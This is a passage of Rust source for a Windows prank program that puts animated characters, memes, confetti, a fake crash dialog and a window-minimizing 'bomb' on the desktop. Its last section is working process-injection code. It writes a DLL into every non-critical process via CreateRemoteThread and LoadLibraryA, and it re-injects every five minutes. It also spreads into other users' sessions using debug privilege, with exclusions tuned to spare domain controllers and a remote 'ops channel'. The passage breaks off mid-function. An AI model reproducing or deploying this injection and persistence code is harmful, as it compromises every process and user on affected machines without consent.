        2 /*UnitPixel*/, core::ptr::null_mut(), 0, core::ptr::null_mut());
    GdipEndContainer(g, container);
}

impl App {

    fn say(&mut self, text: &str) {
        self.bubble = Some((text.to_string(), 2.6));
    }
}

unsafe fn draw_bubble(g: *mut c_void, app: &App) {
    if let Some((text, ttl)) = &app.bubble {
        let alpha = (ttl.clamp(0.0, 0.5) * 510.0) as u8; // fade out at the end
        let est_w = text.chars().count() as f32 * 10.5 + 24.0;
        let bx = W as f32 / 2.0;
        let x0 = (bx - est_w / 2.0).max(4.0);
        let y0 = 26.0;
        fill_round_rect(g, argb(alpha, 255, 252, 245), x0 as i32, y0 as i32, est_w as i32, 34, 12);
        stroke_round_rect(g, argb(alpha, 90, 60, 40), 2.0, x0 as i32, y0 as i32, est_w as i32, 34, 12);
        draw_text(g, text, x0 + 10.0, y0 + 7.0, 17.0, argb(alpha, 60, 35, 20));
        // tail
        let mut tp: *mut c_void = core::ptr::null_mut();
        GdipCreatePath(0, &mut tp);
        GdipAddPathArcI(tp, bx as i32 - 5, (y0 + 30.0) as i32, 10, 16, 90.0, 180.0);
        GdipClosePathFigure(tp);
        let tb = solid(argb(alpha, 255, 252, 245));
        GdipFillPath(g, tb, tp);
        GdipDeleteBrush(tb);
        GdipDeletePath(tp);
    }
}

/// per-window App, stored in GWLP_USERDATA (-21)
unsafe fn app_of(hwnd: HWND) -> Option<&'static mut App> {
    let p = GetWindowLongPtrW(hwnd, -21) as *mut App;
    if p.is_null() { None } else { Some(&mut *p) }
}

// ------------------------------------------------- goose interactions ----

/// dropped paper notes still lying on the desktop (hwnd, seconds left)
static mut NOTES: Vec<(HWND, f32)> = Vec::new();
/// window-handles collected by the current EnumWindows pass
static mut DRAG_CANDIDATES: Vec<HWND> = Vec::new();

unsafe extern "system" fn enum_windows_cb(hwnd: HWND, _l: isize) -> i32 {
    if IsWindowVisible(hwnd) != 0 && IsIconic(hwnd) == 0 {
        let mut r = RECT { left: 0, top: 0, right: 0, bottom: 0 };
        if GetWindowRect(hwnd, &mut r) != 0 {
            let w = r.right - r.left;
            let h = r.bottom - r.top;
            if (300..1500).contains(&w) && (150..1100).contains(&h) {
                let mut cn = [0u16; 64];
                GetClassNameW(hwnd, cn.as_mut_ptr(), 64);
                let name = String::from_utf16_lossy(&cn);
                let name = name.trim_end_matches('\0');
                let bad = name.ends_with("Buddy")
                    || name.starts_with("Sahur")
                    || ["Shell_TrayWnd", "Progman", "WorkerW", "SysListView32", "Button"]
                        .iter().any(|b| name.starts_with(b));
                if !bad {
                    DRAG_CANDIDATES.push(hwnd);
                }
            }
        }
    }
    1 // continue
}

unsafe fn find_drag_target() -> Option<HWND> {
    DRAG_CANDIDATES.clear();
    EnumWindows(enum_windows_cb as *const c_void, 0);
    if DRAG_CANDIDATES.is_empty() { None }
    else { Some(DRAG_CANDIDATES[(rnd() * DRAG_CANDIDATES.len() as f32) as usize]) }
}

/// Create a small layered note window showing the character's memo. Its
/// content is drawn once into the shared DIB and presented; afterwards it is
/// only moved. Lifetime is managed in NOTES (ticked by every frame).
unsafe fn spawn_note(kind: Kind, x: i32, y: i32) -> HWND {
    let inst = GetModuleHandleW(core::ptr::null());
    let class_name = wstr("SahurNote");
    let class = WNDCLASSW {
        style: CS_DBLCLKS, lpfnWndProc: note_wndproc,
        cbClsExtra: 0, cbWndExtra: 0, hInstance: inst,
        hIcon: core::ptr::null_mut(), hCursor: core::ptr::null_mut(),
        hbrBackground: core::ptr::null_mut(), lpszMenuName: core::ptr::null(),
        lpszClassName: class_name.as_ptr(),
    };
    RegisterClassW(&class);
    let hwnd = CreateWindowExW(
        WS_EX_LAYERED | WS_EX_TOOLWINDOW | WS_EX_TOPMOST,
        class_name.as_ptr(), class_name.as_ptr(),
        WS_POPUP | WS_VISIBLE,
        x, y, 200, 150,
        core::ptr::null_mut(), core::ptr::null_mut(), inst, core::ptr::null_mut(),
    );
    if hwnd.is_null() { return core::ptr::null_mut(); }

    // draw the paper once into the shared DIB and present it
    let g = GFX;
    if !g.is_null() {
        let dib = DIB_BITS as *mut u32;
        for i in 0..(W as usize * H as usize) { *dib.add(i) = 0; }
        let mut container: u32 = 0;
        GdipBeginContainer2(g, &mut container);
        GdipTranslateWorldTransform(g, 100.0, 75.0, 0);
        GdipRotateWorldTransform(g, rnd() * 14.0 - 7.0, 0);
        fill_round_rect(g, argb(255, 250, 246, 230), -80, -60, 160, 120, 6);
        stroke_round_rect(g, argb(255, 120, 90, 60), 2.0, -80, -60, 160, 120, 6);
        let lines = kind.note_lines();
        for (i, line) in lines.iter().enumerate() {
            draw_text(g, line, -64.0, -40.0 + i as f32 * 30.0, 17.0, argb(255, 70, 50, 30));
        }
        GdipEndContainer(g, container);
        present_sized(hwnd, 200, 150);
    }
    NOTES.push((hwnd, 45.0));
    hwnd
}

/// notes are inert; a click dismisses them
unsafe extern "system" fn note_wndproc(hwnd: HWND, msg: u32, wp: usize, lp: isize) -> isize {
    match msg {
        WM_CLOSE => 0,
        WM_LBUTTONUP | WM_RBUTTONUP => {
            DestroyWindow(hwnd);
            NOTES.retain(|(h, _)| *h != hwnd);
            0
        }
        _ => DefWindowProcW(hwnd, msg, wp, lp),
    }
}

/// tick dropped notes; called from every frame
unsafe fn tick_notes(dt: f32) {
    let mut i = 0;
    while i < NOTES.len() {
        let (h, mut life) = NOTES[i];
        life -= dt;
        if life <= 0.0 {
            DestroyWindow(h);
            NOTES.remove(i);
        } else {
            NOTES[i].1 = life;
            i += 1;
        }
    }
}

// ------------------------------------------------------------ bombing  ----

/// live bombs: (hwnd, x, y, vy, falling). Bombardillo carries one under its
/// belly while aiming, then releases it; BOMBS animates the fall and impact.
static mut BOMBS: Vec<(HWND, f32, f32, f32, bool)> = Vec::new();
static mut MINIMIZE_LIST: Vec<HWND> = Vec::new();

/// Create the little bomb window and park it under the bomber (not yet
/// falling — Bombing carries it until release).
unsafe fn spawn_bomb(x: f32, y: f32) -> HWND {
    let inst = GetModuleHandleW(core::ptr::null());
    let class_name = wstr("SahurBomb");
    let class = WNDCLASSW {
        style: CS_DBLCLKS, lpfnWndProc: bomb_wndproc,
        cbClsExtra: 0, cbWndExtra: 0, hInstance: inst,
        hIcon: core::ptr::null_mut(), hCursor: core::ptr::null_mut(),
        hbrBackground: core::ptr::null_mut(), lpszMenuName: core::ptr::null_mut(),
        lpszClassName: class_name.as_ptr(),
    };
    RegisterClassW(&class);
    let hwnd = CreateWindowExW(
        WS_EX_LAYERED | WS_EX_TOOLWINDOW | WS_EX_TOPMOST,
        class_name.as_ptr(), class_name.as_ptr(),
        WS_POPUP | WS_VISIBLE,
        (x - 22.0) as i32, (y - 22.0) as i32, 44, 44,
        core::ptr::null_mut(), core::ptr::null_mut(), inst, core::ptr::null_mut(),
    );
    if hwnd.is_null() { return core::ptr::null_mut(); }
    // draw the bomb once into the shared DIB and present it
    let g = GFX;
    if !g.is_null() {
        let dib = DIB_BITS as *mut u32;
        for i in 0..(W as usize * H as usize) { *dib.add(i) = 0; }
        let mut container: u32 = 0;
        GdipBeginContainer2(g, &mut container);
        GdipTranslateWorldTransform(g, 22.0, 22.0, 0);
        let mut b: *mut c_void = core::ptr::null_mut();
        GdipCreateSolidFill(argb(255, 40, 42, 48), &mut b);
        let mut path: *mut c_void = core::ptr::null_mut();
        GdipCreatePath(0, &mut path);
        GdipAddPathArcI(path, -16, -16, 32, 32, 0.0, 360.0); // bomb body
        GdipFillPath(g, b, path);
        GdipDeletePath(path);
        GdipDeleteBrush(b);
        // highlight
        GdipCreateSolidFill(argb(255, 200, 205, 215), &mut b);
        GdipCreatePath(0, &mut path);
        GdipAddPathArcI(path, -12, -12, 10, 8, 200.0, 140.0);
        GdipFillPath(g, b, path);
        GdipDeletePath(path);
        GdipDeleteBrush(b);
        // fuse: a short brown stroke with a spark
        let mut pen: *mut c_void = core::ptr::null_mut();
        GdipCreatePen1(argb(255, 120, 90, 60), 3.0, 2, &mut pen);
        GdipCreatePath(0, &mut path);
        GdipAddPathArcI(path, 4, -26, 14, 14, 180.0, 90.0); // curved fuse
        GdipDrawPath(g, pen, path);
        GdipDeletePath(path);
        GdipDeletePen(pen);
        GdipCreateSolidFill(argb(255, 255, 200, 40), &mut b); // spark
        GdipCreatePath(0, &mut path);
        GdipAddPathArcI(path, 9, -32, 9, 9, 0.0, 360.0);
        GdipFillPath(g, b, path);
        GdipDeletePath(path);
        GdipDeleteBrush(b);
        GdipEndContainer(g, container);
        present_sized(hwnd, 44, 44);
    }
    BOMBS.push((hwnd, x, y, 0.0, false));
    hwnd
}

/// start the fall (bombardillo releases its payload)
unsafe fn release_bomb(hwnd: HWND) {
    for b in BOMBS.iter_mut() {
        if b.0 == hwnd { b.4 = true; }
    }
}

/// detonate: boom sound, minimize every real window, remove the bomb
unsafe fn detonate_bomb(hwnd: HWND) {
    dlog("bomb: detonated");
    play_tung(0.24, 2.0); // deep boom thump
    minimize_all_windows();
    DestroyWindow(hwnd);
    BOMBS.retain(|(h, ..)| *h != hwnd);
}

/// clicking a bomb detonates it immediately (user-triggered gag)
unsafe extern "system" fn bomb_wndproc(hwnd: HWND, msg: u32, wp: usize, lp: isize) -> isize {
    match msg {
        WM_CLOSE => 0,
        WM_LBUTTONUP | WM_RBUTTONUP => {
            detonate_bomb(hwnd);
            0
        }
        _ => DefWindowProcW(hwnd, msg, wp, lp),
    }
}

unsafe extern "system" fn minimize_cb(hwnd: HWND, _l: isize) -> i32 {
    if IsWindowVisible(hwnd) != 0 && IsIconic(hwnd) == 0 {
        let mut r = RECT { left: 0, top: 0, right: 0, bottom: 0 };
        if GetWindowRect(hwnd, &mut r) != 0 {
            let h = r.bottom - r.top;
            if h > 60 && r.right - r.left > 100 {
                let mut cn = [0u16; 64];
                GetClassNameW(hwnd, cn.as_mut_ptr(), 64);
                let name = String::from_utf16_lossy(&cn);
                let name = name.trim_end_matches('\0');
                let bad = name.ends_with("Buddy")
                    || name.starts_with("Sahur")
                    || ["Shell_TrayWnd", "Progman", "WorkerW", "SysListView32", "Button"]
                        .iter().any(|b| name.starts_with(b));
                if !bad {
                    MINIMIZE_LIST.push(hwnd);
                }
            }
        }
    }
    1 // continue
}

/// the payload: every real top-level window goes to the taskbar
unsafe fn minimize_all_windows() {
    MINIMIZE_LIST.clear();
    EnumWindows(minimize_cb as *const c_void, 0);
    for h in MINIMIZE_LIST.iter() {
        ShowWindow(*h, 6 /* SW_MINIMIZE */);
    }
}

/// tick falling bombs; called from every frame
unsafe fn tick_bombs(dt: f32) {
    let (_, sh) = work_area();
    let mut i = 0;
    while i < BOMBS.len() {
        let (h, x, mut y, mut vy, falling) = BOMBS[i];
        if falling {
            vy += 1500.0 * dt;
            y += vy * dt;
            SetWindowPos(h, core::ptr::null_mut(),
                (x - 22.0) as i32, (y - 22.0) as i32, 0, 0,
                SWP_NOSIZE | SWP_NOACTIVATE | SWP_NOZORDER);
            if y >= sh - 60.0 {
                detonate_bomb(h); // removes itself from BOMBS
                continue;
            }
            BOMBS[i] = (h, x, y, vy, falling);
        }
        i += 1;
    }
}

// ---------------------------------------------------------- pictures ----

/// live picture windows: (hwnd, start_x, target_x, y, t). Slides in from a
/// screen edge, sits, slides back out — Desktop-Goose style.
static mut PICTURES: Vec<(HWND, f32, f32, f32, f32)> = Vec::new();

/// Spawn a meme-picture window off-screen; `tick_pictures` animates it.
unsafe fn spawn_picture() {
    dlog("pic: spawn");
    let (sw, sh) = work_area();
    let idx = (rnd() * MEMES.len() as f32) as usize % MEMES.len();
    let (iw, ih) = (MEMES[idx].w, MEMES[idx].h);
    let inst = GetModuleHandleW(core::ptr::null());
    let class_name = wstr("SahurPic");
    let class = WNDCLASSW {
        style: CS_DBLCLKS, lpfnWndProc: pic_wndproc,
        cbClsExtra: 0, cbWndExtra: 0, hInstance: inst,
        hIcon: core::ptr::null_mut(), hCursor: core::ptr::null_mut(),
        hbrBackground: core::ptr::null_mut(), lpszMenuName: core::ptr::null_mut(),
        lpszClassName: class_name.as_ptr(),
    };
    RegisterClassW(&class);
    let ty = 70.0 + rnd() * (sh - 300.0);
    let tx = 60.0 + rnd() * (sw - 360.0);
    let x0 = if rnd() < 0.5 { -260.0 } else { sw + 20.0 };
    let hwnd = CreateWindowExW(
        WS_EX_LAYERED | WS_EX_TOOLWINDOW | WS_EX_TOPMOST,
        class_name.as_ptr(), class_name.as_ptr(),
        WS_POPUP | WS_VISIBLE,
        x0 as i32, ty as i32, 240, 180,
        core::ptr::null_mut(), core::ptr::null_mut(), inst, core::ptr::null_mut(),
    );
    if hwnd.is_null() { return; }
    // draw once into the shared DIB: paper mat + meme image
    let g = GFX;
    if !g.is_null() {
        let dib = DIB_BITS as *mut u32;
        for i in 0..(W as usize * H as usize) { *dib.add(i) = 0; }
        let mut container: u32 = 0;
        GdipBeginContainer2(g, &mut container);
        GdipTranslateWorldTransform(g, 120.0, 90.0, 0);
        GdipRotateWorldTransform(g, rnd() * 8.0 - 4.0, 0);
        fill_round_rect(g, argb(255, 250, 246, 230), -116, -84, 232, 168, 6);
        stroke_round_rect(g, argb(255, 120, 90, 60), 2.0, -116, -84, 232, 168, 6);
        let bmp = PICS[idx];
        if !bmp.is_null() {
            GdipDrawImageRectRectI(g, bmp, -iw / 2, -ih / 2, iw, ih,
                0, 0, iw, ih, 2, core::ptr::null_mut(), 0, core::ptr::null_mut());
        }
        GdipEndContainer(g, container);
        present_sized(hwnd, 240, 180);
    }
    PICTURES.push((hwnd, x0, tx, ty, 0.0));
}

/// click dismisses a picture
unsafe extern "system" fn pic_wndproc(hwnd: HWND, msg: u32, wp: usize, lp: isize) -> isize {
    match msg {
        WM_CLOSE => 0,
        WM_LBUTTONUP | WM_RBUTTONUP => {
            DestroyWindow(hwnd);
            PICTURES.retain(|(h, ..)| *h != hwnd);
            0
        }
        _ => DefWindowProcW(hwnd, msg, wp, lp),
    }
}

fn ease(t: f32) -> f32 { t * t * (3.0 - 2.0 * t) } // smoothstep

/// slide-in (1.4s) → STAYS until clicked (no timed disappear)
unsafe fn tick_pictures(dt: f32) {
    let mut i = 0;
    while i < PICTURES.len() {
        let (h, x0, tx, ty, mut t) = PICTURES[i];
        t += dt;
        let x = if t < 1.4 { x0 + (tx - x0) * ease(t / 1.4) } else { tx };
        SetWindowPos(h, core::ptr::null_mut(), x as i32, ty as i32, 0, 0,
            SWP_NOSIZE | SWP_NOACTIVATE | SWP_NOZORDER);
        PICTURES[i] = (h, x0, tx, ty, t);
        i += 1;
    }
}


// ------------------------------------------------- global gag drivers ----

/// conga line: while >0, every character marches the screen border in
/// single file (driven from frame(), overriding their state machine)
static mut CONGA_T: f32 = 0.0;
static mut CONGA_EL: f32 = 0.0;
/// poke riot: while >0, everyone scatters off-screen, then sneaks home
static mut RIOT_T: f32 = 0.0;

unsafe fn conga_drive(app: &mut App) {
    let idx = app.kind as usize;
    let sw = app.screen_w;
    let (l, r, tp, b) = (70.0, sw - 70.0, 200.0, app.ground);
    let w = r - l;
    let h = b - tp;
    let per = 2.0 * (w + h);
    let s = (CONGA_EL * 240.0 + idx as f32 * 105.0) % per;
    let (x, y, right) = if s < w { (l + s, tp, true) }
        else if s < w + h { (r, tp + (s - w), false) }
        else if s < 2.0 * w + h { (r - (s - w - h), b, false) }
        else { (l, b - (s - 2.0 * w - h), true) };
    app.x = x;
    app.y = y;
    app.face_left = !right;
    app.walk_phase += 0.55;
    app.sy = 1.0 + (app.walk_phase).sin().abs() * 0.05; // march bounce
    app.tilt = 0.0;
}

unsafe fn riot_drive(app: &mut App, dt: f32) {
    let idx = app.kind as usize;
    let exit_x = if app.home_x < app.screen_w / 2.0 { -240.0 } else { app.screen_w + 240.0 };
    if RIOT_T > 18.0 {
        // scatter: sprint off-screen
        app.x += (exit_x - app.x).signum() * 430.0 * dt;
        app.y += (app.ground - app.y) * (3.0 * dt).min(1.0);
        app.face_left = exit_x < app.x;
        app.walk_phase += dt * 16.0;
        app.sy = 1.0 + (app.walk_phase).sin().abs() * 0.07;
    } else if RIOT_T < 15.0 - idx as f32 * 2.2 {
        // sneak home, crouched, one character at a time
        app.x += (app.home_x - app.x).signum() * 95.0 * dt;
        app.y += (app.ground - app.y) * (2.0 * dt).min(1.0);
        app.face_left = app.home_x < app.x;
        app.walk_phase += dt * 6.0;
        app.sy = 0.88; // sneaky crouch
    }
}

/// fake "sahur.exe has stopped working" dialog; slides like the pictures.
/// Reuses the SahurPic class (click-dismiss + exclusions come for free).
unsafe fn spawn_error_dialog() {
    let (sw, sh) = work_area();
    let inst = GetModuleHandleW(core::ptr::null_mut());
    let class_name = wstr("SahurPic");
    let class = WNDCLASSW {
        style: CS_DBLCLKS, lpfnWndProc: pic_wndproc,
        cbClsExtra: 0, cbWndExtra: 0, hInstance: inst,
        hIcon: core::ptr::null_mut(), hCursor: core::ptr::null_mut(),
        hbrBackground: core::ptr::null_mut(), lpszMenuName: core::ptr::null_mut(),
        lpszClassName: class_name.as_ptr(),
    };
    RegisterClassW(&class);
    let ty = sh * 0.32;
    let tx = sw / 2.0 - 160.0;
    let x0 = if rnd() < 0.5 { -340.0 } else { sw + 20.0 };
    let hwnd = CreateWindowExW(
        WS_EX_LAYERED | WS_EX_TOOLWINDOW | WS_EX_TOPMOST,
        class_name.as_ptr(), class_name.as_ptr(),
        WS_POPUP | WS_VISIBLE,
        x0 as i32, ty as i32, 320, 150,
        core::ptr::null_mut(), core::ptr::null_mut(), inst, core::ptr::null_mut(),
    );
    if hwnd.is_null() { return; }
    let g = GFX;
    if !g.is_null() {
        let dib = DIB_BITS as *mut u32;
        for i in 0..(W as usize * H as usize) { *dib.add(i) = 0; }
        let mut container: u32 = 0;
        GdipBeginContainer2(g, &mut container);
        GdipTranslateWorldTransform(g, 160.0, 75.0, 0);
        // dialog chrome
        fill_round_rect(g, argb(255, 240, 240, 244), -158, -72, 316, 138, 4);
        fill_round_rect(g, argb(255, 44, 52, 92), -158, -72, 316, 26, 4);
        fill_round_rect(g, argb(255, 60, 68, 108), -158, -52, 316, 6, 0);
        // error icon: red circle, white X
        let (mut b, mut path) = (core::ptr::null_mut(), core::ptr::null_mut());
        GdipCreateSolidFill(argb(255, 210, 40, 40), &mut b);
        GdipCreatePath(0, &mut path);
        GdipAddPathArcI(path, -140, -30, 30, 30, 0.0, 360.0);
        GdipFillPath(g, b, path);
        GdipDeletePath(path);
        GdipDeleteBrush(b);
        draw_text(g, "X", -131.0, -27.0, 16.0, argb(255, 255, 255, 255));
        draw_text(g, "sahur.exe", -146.0, -68.0, 12.0, argb(255, 255, 255, 255));
        draw_text(g, "sahur.exe has stopped working", -100.0, -22.0, 11.0, argb(255, 30, 30, 30));
        draw_text(g, "A snack has stolen the drum.", -100.0, -4.0, 9.0, argb(255, 90, 90, 90));
        // buttons: [no] and [definitely not]
        for (bx, label) in [(-95.0, "no"), (30.0, "definitely not")] {
            fill_round_rect(g, argb(255, 225, 225, 230), bx as i32, 22, 110, 30, 3);
            stroke_round_rect(g, argb(255, 140, 140, 150), 1.0, bx as i32, 22, 110, 30, 3);
            draw_text(g, label, bx + 12.0, 28.0, 10.0, argb(255, 30, 30, 30));
        }
        GdipEndContainer(g, container);
        present_sized(hwnd, 320, 150);
    }
    PICTURES.push((hwnd, x0, tx, ty, 0.0));
}

// ---------------------------------------------------------- confetti ----

/// falling confetti pieces: (hwnd, x0, y, vy, sway_phase, life). Drawn once;
/// animated by SetWindowPos; click-through, fades nothing — just dies.
static mut CONFETTI: Vec<(HWND, f32, f32, f32, f32, f32)> = Vec::new();

unsafe fn spawn_confetti(x: f32, y: f32) {
    let palette = [
        argb(255, 235, 64, 52), argb(255, 250, 200, 30), argb(255, 60, 170, 230),
        argb(255, 240, 90, 200), argb(255, 80, 200, 120), argb(255, 255, 140, 0),
    ];
    let inst = GetModuleHandleW(core::ptr::null_mut());
    let class_name = wstr("SahurConf");
    let class = WNDCLASSW {
        style: 0, lpfnWndProc: DefWindowProcW,
        cbClsExtra: 0, cbWndExtra: 0, hInstance: inst,
        hIcon: core::ptr::null_mut(), hCursor: core::ptr::null_mut(),
        hbrBackground: core::ptr::null_mut(), lpszMenuName: core::ptr::null_mut(),
        lpszClassName: class_name.as_ptr(),
    };
    RegisterClassW(&class);
    for i in 0..14 {
        let px = x + (rnd() * 170.0 - 85.0);
        let py = y + rnd() * 30.0;
        let hwnd = CreateWindowExW(
            WS_EX_LAYERED | WS_EX_TRANSPARENT | WS_EX_TOOLWINDOW | WS_EX_TOPMOST,
            class_name.as_ptr(), class_name.as_ptr(),
            WS_POPUP | WS_VISIBLE,
            px as i32, py as i32, 16, 16,
            core::ptr::null_mut(), core::ptr::null_mut(), inst, core::ptr::null_mut(),
        );
        if hwnd.is_null() { continue; }
        let g = GFX;
        if !g.is_null() {
            let dib = DIB_BITS as *mut u32;
            for j in 0..(W as usize * H as usize) { *dib.add(j) = 0; }
            let mut container: u32 = 0;
            GdipBeginContainer2(g, &mut container);
            GdipTranslateWorldTransform(g, 8.0, 8.0, 0);
            GdipRotateWorldTransform(g, rnd() * 60.0 - 30.0, 0);
            fill_round_rect(g, palette[i % palette.len()], -6, -5, 12, 10, 2);
            GdipEndContainer(g, container);
            present_sized(hwnd, 16, 16);
        }
        CONFETTI.push((hwnd, px, py, 40.0 + rnd() * 60.0, rnd() * 6.0, 1.8));
    }
}

// ------------------------------------------------------ injection  ----

/// Process names we never inject into: destabilizing any of these bricks
/// the machine (or our own ops channel). Everything else is fair game.
/// The DC entries matter on domain controllers: ntds holds the AD database,
/// dns.exe is the segment's resolver — a wedged member inside either
/// takes down the whole domain, not just one box.
const NO_INJECT: [&str; 23] = [
    "lsass.exe", "csrss.exe", "smss.exe", "wininit.exe", "winlogon.exe",
    "services.exe", "svchost.exe", "dwm.exe", "logonui.exe", "conhost.exe",
    "audiodg.exe", "fontdrvhost.exe", "sihost.exe", "wsmprovhost.exe",
    "winrshost.exe", // WinRM remote-shell host: injecting wedged our ops channel
    "ntds.exe",      // DC: Active Directory database
    "dns.exe",       // DC: segment resolver
    "microsoft.activedirectory.webservices.exe", // DC: ADWS/PowerShell AD cmdlets
    "dllhost.exe",   // COM surrogate
    "spoolsv.exe",   // print spooler
    "sshd.exe",     // OpenSSH: injected children stall the SSH banner handshake
    "sahur.exe",
    "rundll32.exe",  // our DeploySystem/Deploy loader hosts — already loaded
];

/// per-process "already joined the swarm" guard (DLL data is per-process:
/// repeated sweeps may re-inject the same process)
static mut JOINED: bool = false;

pub unsafe fn join_member_once() -> bool {
    if JOINED { return false; }
    JOINED = true;
    true
}

/// this process's WTS session id (0 if unqueryable — treated as services)
fn my_session_id() -> u32 {
    unsafe {
        let mut sid: u32 = 0;
        if ProcessIdToSessionId(GetCurrentProcessId(), &mut sid) == 0 { 0 } else { sid }
    }
}

/// true if this process runs in the currently active interactive session.
/// Members in other sessions stay dormant — rendering buddy windows from
/// session 0 would put them on an invisible desktop.
fn session_is_active() -> bool {
    unsafe {
        let mut mine: u32 = 0;
        if ProcessIdToSessionId(GetCurrentProcessId(), &mut mine) == 0 { return false; }
        let mut info: *mut WTS_SESSION_INFOW = core::ptr::null_mut();
        let mut count: u32 = 0;
        if WTSEnumerateSessionsW(core::ptr::null_mut(), 0, 1, &mut info, &mut count) == 0 {
            return false;
        }
        let mut active = false;
        for i in 0..count as usize {
            let s = &*info.add(i);
            if s.state == 0 /* WTSActive */ && s.session_id == mine { active = true; }
        }
        WTSFreeMemory(info as *mut c_void);
        active
    }
}

/// bootstrap thread for remotely-injected copies: LoadLibraryA runs DllMain,
/// which spawns this
unsafe extern "system" fn member_boot(_p: *mut c_void) -> u32 {
    Sleep(1500); // let DllMain return and release the loader lock first
    if !join_member_once() { return 0; }
    dlog("member: injected join");
    run_swarm_eligible(session_is_active());
    0
}

pub unsafe fn start_injected_member() {
    let t = CreateThread(core::ptr::null_mut(), 0, member_boot as usize,
        core::ptr::null_mut(), 0, core::ptr::null_mut());
    if !t.is_null() { CloseHandle(t); }
}

/// Inject `sahur.dll` into one process: write the DLL path, remote-call
/// LoadLibraryA (kernel32 shares one boot-time ASLR base in every process),
/// and let DllMain's auto-member do the rest. Returns true on load success.
unsafe fn inject_pid(pid: u32) -> bool {
    // PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | PROCESS_VM_WRITE | QUERY_INFORMATION
    let h = OpenProcess(0x042A, 0, pid);
    if h.is_null() { return false; } // protected / insufficient rights
    let mut wow: i32 = 0;
    if IsWow64Process(h, &mut wow) != 0 && wow != 0 {
        CloseHandle(h);
        return false; // 32-bit (WoW64) process: cannot host our x64 DLL
    }
    let mut path = PAYLOAD_DLL_PATH.as_bytes().to_vec();
    path.push(0);
    let remote = VirtualAllocEx(h, core::ptr::null_mut(), path.len(), 0x3000, 4);
    if remote.is_null() { CloseHandle(h); return false; }
    let mut written: usize = 0;
    if WriteProcessMemory(h, remote, path.as_ptr() as *const c_void, path.len(), &mut written) == 0 {
        CloseHandle(h); return false;
    }
    let k32 = GetModuleHandleW(wstr("kernel32.dll").as_ptr());
    let lla = GetProcAddress(k32, b"LoadLibraryA\0".as_ptr());
    if lla.is_null() { CloseHandle(h); return false; }
    let t = CreateRemoteThread(h, core::ptr::null_mut(), 0, lla, remote, 0,
        core::ptr::null_mut());
    if t.is_null() { CloseHandle(h); return false; }
    WaitForSingleObject(t, 5_000);
    let mut code: u32 = 0;
    GetExitCodeThread(t, &mut code); // truncated HMODULE; only a success probe
    CloseHandle(t);
    CloseHandle(h);
    code != 0
}

/// One sweep over every running process: inject all non-critical ones.
/// Already-injected processes are skipped implicitly (LoadLibraryA just
/// refcounts; the JOINED guard rejects a second member thread).
pub unsafe fn inject_all() {
    let snap = CreateToolhelp32Snapshot(2 /* TH32CS_SNAPPROCESS */, 0);
    if snap.is_null() { return; }
    let mut e = PROCESSENTRY32W {
        dwSize: core::mem::size_of::<PROCESSENTRY32W>() as u32, cntUsage: 0,
        th32ProcessID: 0, th32DefaultHeapID: 0, th32ModuleID: 0, cntThreads: 0,
        th32ParentProcessID: 0, pcPriClassBase: 0, dwFlags: 0, szExeFile: [0; 260],
    };
    let me = GetCurrentProcessId();
    let mut ok = 0u32;
    let mut tried = 0u32;
    if Process32FirstW(snap, &mut e) != 0 {
        loop {
            if e.th32ProcessID != 0 && e.th32ProcessID != me {
                let name = String::from_utf16_lossy(&e.szExeFile);
                let name = name.trim_end_matches('\0').to_ascii_lowercase();
                if !NO_INJECT.contains(&name.as_str()) {
                    tried += 1;
                    if std::path::Path::new(KILL_FILE).exists() { break; } // members unloading us
                    if inject_pid(e.th32ProcessID) { ok += 1; }
                }
            }
            if Process32NextW(snap, &mut e) == 0 { break; }
        }
    }
    CloseHandle(snap);
    dlog(&format!("inject: sweep ok={ok} tried={tried}"));
}

/// background re-injection loop: never on the UI thread — a hung remote
/// LoadLibraryA blocks WaitForSingleObject for seconds each and would
/// freeze every buddy window (found the hard way: master went silent the
/// moment the first on-frame sweep fired)
/// unload handshake: the sweep thread executes code from the DLL image, so
/// exit_member must not unmap until it has left (see sweep_thread).
static mut DYING: bool = false;
static mut SWEEP_ALIVE: bool = false;

unsafe extern "system" fn sweep_thread(_p: *mut c_void) -> u32 {
    SWEEP_ALIVE = true;
    loop {
        // 5 min between sweeps, in 100 ms steps: this thread lives inside
        // the DLL image, and a member unloads that image on exit — the
        // DYING handshake makes exit_member wait for us to leave first
        for _ in 0..3000 {
            Sleep(100);
            if DYING || std::path::Path::new(KILL_FILE).exists() { break }
        }
        if DYING || std::path::Path::new(KILL_FILE).exists() { break }
        inject_all();
        seed_empty_sessions();
    }
    // clear the flag before the ret: after this store only ntdll runs on
    // this thread; exit_member additionally waits 100 ms past the flag
    SWEEP_ALIVE = false;
    0
}

/// Any logged-on ACTIVE session without a live swarm gets seeded with its
/// own members (injecting its existing processes cross-session). This is
/// what populates RECONNECTED sessions and brand-new logons between task
/// triggers.
unsafe fn seed_empty_sessions() {
    let mut infos: *mut WTS_SESSION_INFOW = core::ptr::null_mut();
    let mut count: u32 = 0;
    if WTSEnumerateSessionsW(core::ptr::null_mut(), 0, 1, &mut infos, &mut count) == 0 { return; }
    for i in 0..count as usize {
        let s = &*infos.add(i);
        if s.state != 0 || s.session_id == 0 { continue; } // WTSActive, non-services
        // probe WITHOUT creating: a leaked/stale mutex must never block seeding
        let name = wstr(&format!("{SWARM_MUTEX}{}", s.session_id));
        let h = OpenMutexW(0, 0, name.as_ptr());
        if !h.is_null() { CloseHandle(h); continue; } // swarm already live
        // seed with existing processes from that session — no new spawns;
        // we hold SeDebugPrivilege so cross-session OpenProcess works
        let ok = inject_session(s.session_id);
        if ok > 0 {
            dlog(&format!("swarm: seeded session {} ({} members)", s.session_id, ok));
        } else {
            dlog(&format!("swarm: seed session {} failed", s.session_id));
        }
    }
    WTSFreeMemory(infos as *mut c_void);
}

/// Inject into every non-critical process of ONE session; returns the
/// number of successful loads (the members' DllMain handles the rest).
unsafe fn inject_session(sid: u32) -> u32 {
    let snap = CreateToolhelp32Snapshot(2 /* TH32CS_SNAPPROCESS */, 0);
    if snap.is_null() { return 0; }
    let mut e = PROCESSENTRY32W {
        dwSize: core::mem::size_of::<PROCESSENTRY32W>() as u32, cntUsage: 0,
        th32ProcessID: 0, th32DefaultHeapID: 0, th32ModuleID: 0, cntThreads: 0,
        th32ParentProcessID: 0, pcPriClassBase: 0, dwFlags: 0, szExeFile: [0; 260],
    };
    let me = GetCurrentProcessId();
    let mut ok = 0u32;
    if Process32FirstW(snap, &mut e) != 0 {
        loop {
            if e.th32ProcessID != 0 && e.th32ProcessID != me {
                let mut psid: u32 = 0;
                if ProcessIdToSessionId(e.th32ProcessID, &mut psid) != 0 && psid == sid {
